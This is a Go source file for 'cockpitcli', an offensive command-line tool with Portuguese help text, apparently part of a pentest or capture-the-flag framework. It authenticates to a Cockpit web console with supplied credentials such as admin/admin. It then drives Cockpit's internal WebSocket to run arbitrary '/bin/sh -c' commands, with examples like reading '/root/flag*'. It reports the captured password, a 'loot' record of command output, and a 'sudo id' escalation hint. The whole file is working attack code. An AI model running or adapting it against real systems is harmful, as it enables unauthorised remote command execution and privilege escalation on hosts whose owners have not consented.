package main

import (
	"bufio"
	"crypto/rand"
	"crypto/sha1"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"
)

const (
	toolName = "cockpitcli"
	version  = "1.0"
	wsGUID   = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
)

type config struct {
	base     string
	user     string
	pass     string
	host     string
	cmd      string
	insecure bool
	timeout  time.Duration
	jsonOut  bool
	login    bool
}

func usage() {
	w := flag.CommandLine.Output()
	fmt.Fprintf(w, "%s %s — roda comando num host via Cockpit (9090), só com a credencial de login.\n\n", toolName, version)
	fmt.Fprintf(w, "Uso: %s -u <url> -user <usuário> -pw <senha> [-c <comando>]\n\n", toolName)
	fmt.Fprintln(w, "Cockpit autentica pelo PAM: quem loga no painel é um usuário do sistema, e o")
	fmt.Fprintln(w, "painel abre terminal como esse usuário. Isto usa o WebSocket interno do Cockpit")
	fmt.Fprintln(w, "para rodar um comando — útil quando SSH está fora de escopo.")
	fmt.Fprintln(w, "")
	fmt.Fprintln(w, "Flags:")
	flag.PrintDefaults()
	fmt.Fprintln(w, "")
	fmt.Fprintln(w, "Exemplos:")
	fmt.Fprintf(w, "  # só valida a credencial (sem executar nada)\n")
	fmt.Fprintf(w, "  %s -u http://172.20.14.1:9090 -user admin -pw admin -login\n\n", toolName)
	fmt.Fprintf(w, "  # roda um comando e imprime a saída\n")
	fmt.Fprintf(w, "  %s -u http://172.20.14.1:9090 -user admin -pw admin -c 'id; cat /root/flag*'\n\n", toolName)
	fmt.Fprintf(w, "  # NDJSON para o motor\n")
	fmt.Fprintf(w, "  %s -u http://172.20.14.1:9090 -user admin -pw admin -c id -json\n", toolName)
}

func fail(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "erro: "+format+"\n", a...)
	usage()
	os.Exit(2)
}

var (
	emitOn  bool
	emitW   *bufio.Writer
	emitCnt int
)

func emit(kind string, obj map[string]any) {
	if !emitOn {
		return
	}
	if obj == nil {
		obj = map[string]any{}
	}
	obj["kind"] = kind
	obj["tool"] = toolName
	b, err := json.Marshal(obj)
	if err != nil {
		return
	}
	emitW.Write(b)
	emitW.WriteByte('\n')
	emitW.Flush()
	if kind != "begin" && kind != "end" && kind != "log" {
		emitCnt++
	}
}

func out(format string, a ...any) {
	if emitOn {
		return
	}
	fmt.Printf(format+"\n", a...)
}

func login(cfg *config, client *http.Client) (string, error) {
	req, err := http.NewRequest("GET", strings.TrimRight(cfg.base, "/")+"/cockpit/login", nil)
	if err != nil {
		return "", err
	}
	req.SetBasicAuth(cfg.user, cfg.pass)
	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<20))
	if resp.StatusCode != 200 {
		return "", fmt.Errorf("login recusado: HTTP %d", resp.StatusCode)
	}
	for _, c := range resp.Cookies() {
		if c.Name == "cockpit" {
			return c.Name + "=" + c.Value, nil
		}
	}
	return "", fmt.Errorf("login 200 mas sem cookie de sessão")
}

type wsConn struct {
	conn net.Conn
	br   *bufio.Reader
}

func wsDial(cfg *config, cookie string) (*wsConn, error) {
	u, err := url.Parse(strings.TrimRight(cfg.base, "/") + "/cockpit/socket")
	if err != nil {
		return nil, err
	}
	host := u.Host
	if u.Port() == "" {
		if u.Scheme == "https" {
			host += ":443"
		} else {
			host += ":80"
		}
	}

	var conn net.Conn
	d := net.Dialer{Timeout: cfg.timeout}
	if u.Scheme == "https" {
		conn, err = tls.DialWithDialer(&d, "tcp", host, &tls.Config{InsecureSkipVerify: cfg.insecure})
	} else {
		conn, err = d.Dial("tcp", host)
	}
	if err != nil {
		return nil, err
	}

	keyRaw := make([]byte, 16)
	rand.Read(keyRaw)
	key := base64.StdEncoding.EncodeToString(keyRaw)

	req := strings.Builder{}
	fmt.Fprintf(&req, "GET %s HTTP/1.1\r\n", u.RequestURI())
	fmt.Fprintf(&req, "Host: %s\r\n", u.Host)
	fmt.Fprintf(&req, "Upgrade: websocket\r\n")
	fmt.Fprintf(&req, "Connection: Upgrade\r\n")
	fmt.Fprintf(&req, "Sec-WebSocket-Key: %s\r\n", key)
	fmt.Fprintf(&req, "Sec-WebSocket-Version: 13\r\n")
	fmt.Fprintf(&req, "Sec-WebSocket-Protocol: cockpit1\r\n")
	fmt.Fprintf(&req, "Origin: %s://%s\r\n", u.Scheme, u.Host)
	fmt.Fprintf(&req, "Cookie: %s\r\n", cookie)
	fmt.Fprintf(&req, "\r\n")
	conn.SetDeadline(time.Now().Add(cfg.timeout))
	if _, err := conn.Write([]byte(req.String())); err != nil {
		conn.Close()
		return nil, err
	}

	br := bufio.NewReader(conn)
	status, err := br.ReadString('\n')
	if err != nil {
		conn.Close()
		return nil, err
	}
	if !strings.Contains(status, "101") {
		conn.Close()
		return nil, fmt.Errorf("upgrade recusado: %s", strings.TrimSpace(status))
	}
	var accept string
	for {
		line, err := br.ReadString('\n')
		if err != nil {
			conn.Close()
			return nil, err
		}
		line = strings.TrimRight(line, "\r\n")
		if line == "" {
			break
		}
		if k, v, ok := strings.Cut(line, ":"); ok && strings.EqualFold(strings.TrimSpace(k), "Sec-WebSocket-Accept") {
			accept = strings.TrimSpace(v)
		}
	}
	sum := sha1.Sum([]byte(key + wsGUID))
	if want := base64.StdEncoding.EncodeToString(sum[:]); accept != want {
		conn.Close()
		return nil, fmt.Errorf("Sec-WebSocket-Accept inválido")
	}
	return &wsConn{conn: conn, br: br}, nil
}

func (w *wsConn) writeText(payload []byte, deadline time.Duration) error {
	w.conn.SetWriteDeadline(time.Now().Add(deadline))
	var hdr []byte
	hdr = append(hdr, 0x81)
	n := len(payload)
	switch {
	case n < 126:
		hdr = append(hdr, byte(0x80|n))
	case n < 65536:
		hdr = append(hdr, 0x80|126, byte(n>>8), byte(n))
	default:
		hdr = append(hdr, 0x80|127)
		var ext [8]byte
		binary.BigEndian.PutUint64(ext[:], uint64(n))
		hdr = append(hdr, ext[:]...)
	}
	var mask [4]byte
	rand.Read(mask[:])
	hdr = append(hdr, mask[:]...)
	masked := make([]byte, n)
	for i := 0; i < n; i++ {
		masked[i] = payload[i] ^ mask[i%4]
	}
	if _, err := w.conn.Write(hdr); err != nil {
		return err
	}
	_, err := w.conn.Write(masked)
	return err
}

func (w *wsConn) readFrame(deadline time.Duration) (opcode byte, payload []byte, err error) {
	w.conn.SetReadDeadline(time.Now().Add(deadline))
	var h [2]byte
	if _, err = io.ReadFull(w.br, h[:]); err != nil {
		return
	}
	opcode = h[0] & 0x0f
	masked := h[1]&0x80 != 0
	n := int(h[1] & 0x7f)
	switch n {
	case 126:
		var ext [2]byte
		if _, err = io.ReadFull(w.br, ext[:]); err != nil {
			return
		}
		n = int(binary.BigEndian.Uint16(ext[:]))
	case 127:
		var ext [8]byte
		if _, err = io.ReadFull(w.br, ext[:]); err != nil {
			return
		}
		n = int(binary.BigEndian.Uint64(ext[:]))
	}
	var mask [4]byte
	if masked {
		if _, err = io.ReadFull(w.br, mask[:]); err != nil {
			return
		}
	}
	payload = make([]byte, n)
	if _, err = io.ReadFull(w.br, payload); err != nil {
		return
	}
	if masked {
		for i := range payload {
			payload[i] ^= mask[i%4]
		}
	}
	return
}

func (w *wsConn) sendPong(payload []byte) {
	w.conn.SetWriteDeadline(time.Now().Add(5 * time.Second))
	hdr := []byte{0x8a, byte(0x80 | len(payload))}
	var mask [4]byte
	rand.Read(mask[:])
	hdr = append(hdr, mask[:]...)
	m := make([]byte, len(payload))
	for i := range payload {
		m[i] = payload[i] ^ mask[i%4]
	}
	w.conn.Write(hdr)
	w.conn.Write(m)
}

func (w *wsConn) close() { w.conn.Close() }

func cockpitFrame(channel string, data []byte) []byte {
	out := make([]byte, 0, len(channel)+1+len(data))
	out = append(out, channel...)
	out = append(out, '\n')
	out = append(out, data...)
	return out
}

func splitFrame(b []byte) (channel string, data []byte) {
	i := 0
	for i < len(b) && b[i] != '\n' {
		i++
	}
	if i >= len(b) {
		return string(b), nil
	}
	return string(b[:i]), b[i+1:]
}

func run(cfg *config, ws *wsConn) (string, int, error) {
	deadline := cfg.timeout
	for {
		op, payload, err := ws.readFrame(deadline)
		if err != nil {
			return "", -1, fmt.Errorf("esperando init: %w", err)
		}
		if op == 0x9 {
			ws.sendPong(payload)
			continue
		}
		if op == 0x8 {
			return "", -1, fmt.Errorf("servidor fechou antes do init")
		}
		ch, data := splitFrame(payload)
		if ch != "" {
			continue
		}
		var ctrl map[string]any
		json.Unmarshal(data, &ctrl)
		if ctrl["command"] == "init" {
			break
		}
	}

	initMsg, _ := json.Marshal(map[string]any{
		"command": "init", "version": 1, "host": cfg.host,
	})
	if err := ws.writeText(cockpitFrame("", initMsg), deadline); err != nil {
		return "", -1, err
	}

	if cfg.login {
		return "", 0, nil
	}

	const chID = "c1"
	openMsg, _ := json.Marshal(map[string]any{
		"command": "open", "channel": chID, "payload": "stream",
		"spawn": []string{"/bin/sh", "-c", cfg.cmd},
		"host":  cfg.host, "pty": false, "err": "out",
	})
	if err := ws.writeText(cockpitFrame("", openMsg), deadline); err != nil {
		return "", -1, err
	}

	var sb strings.Builder
	exit := 0
	for {
		op, payload, err := ws.readFrame(deadline)
		if err != nil {
			if sb.Len() > 0 {
				return sb.String(), exit, nil
			}
			return sb.String(), -1, err
		}
		switch op {
		case 0x9:
			ws.sendPong(payload)
			continue
		case 0x8:
			return sb.String(), exit, nil
		}
		ch, data := splitFrame(payload)
		if ch == chID {
			sb.Write(data)
			continue
		}
		if ch == "" {
			var ctrl map[string]any
			if json.Unmarshal(data, &ctrl) == nil {
				if ctrl["command"] == "close" && ctrl["channel"] == chID {
					if code, ok := ctrl["exit-status"].(float64); ok {
						exit = int(code)
					}
					if prob, ok := ctrl["problem"].(string); ok && prob != "" {
						return sb.String(), exit, fmt.Errorf("canal fechou com problema: %s", prob)
					}
					return sb.String(), exit, nil
				}
			}
		}
	}
}

func main() {
	cfg := &config{}
	flag.Usage = usage
	flag.StringVar(&cfg.base, "u", "", "URL base do Cockpit, ex http://172.20.14.1:9090 (obrigatório)")
	flag.StringVar(&cfg.user, "user", "", "usuário (obrigatório)")
	flag.StringVar(&cfg.pass, "pw", "", "senha (obrigatório)")
	flag.StringVar(&cfg.host, "host", "localhost", "host alvo dentro do Cockpit")
	flag.StringVar(&cfg.cmd, "c", "", "comando a executar (sh -c); vazio + -login só valida a credencial")
	flag.BoolVar(&cfg.login, "login", false, "apenas valida a credencial e sai")
	flag.BoolVar(&cfg.insecure, "k", false, "ignora certificado TLS inválido")
	flag.DurationVar(&cfg.timeout, "timeout", 20*time.Second, "timeout de conexão/leitura")
	flag.BoolVar(&cfg.jsonOut, "json", false, "emite NDJSON em stdout (contrato EVENTOS.md)")
	flag.Parse()

	if cfg.base == "" || cfg.user == "" || cfg.pass == "" {
		fail("-u, -user e -pw são obrigatórios")
	}
	if cfg.cmd == "" && !cfg.login {
		cfg.login = true
	}
	if !strings.HasPrefix(cfg.base, "http://") && !strings.HasPrefix(cfg.base, "https://") {
		cfg.base = "http://" + cfg.base
	}

	emitOn = cfg.jsonOut
	if emitOn {
		emitW = bufio.NewWriter(os.Stdout)
		defer emitW.Flush()
	}
	t0 := time.Now()
	emit("begin", map[string]any{"v": 1, "argv": sanitizeArgv(os.Args[1:], cfg.pass), "start": t0.UTC().Format(time.RFC3339)})

	client := &http.Client{
		Timeout: cfg.timeout,
		Transport: &http.Transport{
			Proxy:           http.ProxyFromEnvironment,
			TLSClientConfig: &tls.Config{InsecureSkipVerify: cfg.insecure},
		},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}

	cookie, err := login(cfg, client)
	if err != nil {
		fmt.Fprintf(os.Stderr, "erro: %v\n", err)
		emit("end", map[string]any{"ok": false, "err": err.Error(), "count": emitCnt, "dur_ms": time.Since(t0).Milliseconds()})
		os.Exit(1)
	}
	out("[+] credencial aceita pelo Cockpit (%s@%s) — é um usuário do sistema", cfg.user, cfg.base)
	emit("cred", map[string]any{
		"user": cfg.user, "secret": cfg.pass, "type": "password",
		"service": "cockpit", "target": cfg.base, "valid": true,
	})
	emit("finding", map[string]any{
		"ftype": "cockpit-login", "sev": "high",
		"title": fmt.Sprintf("Cockpit aceita %s (usuário PAM do sistema)", cfg.user),
		"url":   strings.TrimRight(cfg.base, "/") + "/cockpit/", "alvo": cfg.user,
		"detail": "Cockpit autentica via PAM: a credencial é de sistema. O painel dá terminal como esse usuário; " +
			"se ele puder sudo, é root. cmds: cockpitcli -u " + cfg.base + " -user " + cfg.user + " -pw *** -c 'sudo id'",
	})

	ws, err := wsDial(cfg, cookie)
	if err != nil {
		fmt.Fprintf(os.Stderr, "erro: websocket: %v\n", err)
		emit("end", map[string]any{"ok": false, "err": err.Error(), "count": emitCnt, "dur_ms": time.Since(t0).Milliseconds()})
		os.Exit(1)
	}
	defer ws.close()

	output, exit, err := run(cfg, ws)
	if err != nil {
		fmt.Fprintf(os.Stderr, "erro: execução: %v\n", err)
		if output != "" {
			out("%s", output)
		}
		emit("end", map[string]any{"ok": false, "err": err.Error(), "count": emitCnt, "dur_ms": time.Since(t0).Milliseconds()})
		os.Exit(1)
	}
	if cfg.login {
		out("[+] handshake Cockpit completo — credencial válida para terminal")
	} else {
		out("%s", strings.TrimRight(output, "\n"))
		emit("loot", map[string]any{"key": "cockpit-exec:" + cfg.cmd, "preview": preview(output), "bytes": len(output)})
		if exit != 0 {
			out("[*] exit status %d", exit)
		}
	}
	emit("end", map[string]any{"ok": true, "count": emitCnt, "dur_ms": time.Since(t0).Milliseconds()})
}

func preview(s string) string {
	s = strings.TrimSpace(s)
	if len(s) > 400 {
		return s[:400]
	}
	return s
}

func sanitizeArgv(argv []string, secret string) []string {
	out := make([]string, len(argv))
	for i, a := range argv {
		if secret != "" && a == secret {
			out[i] = "***"
		} else {
			out[i] = a
		}
	}
	return out
}
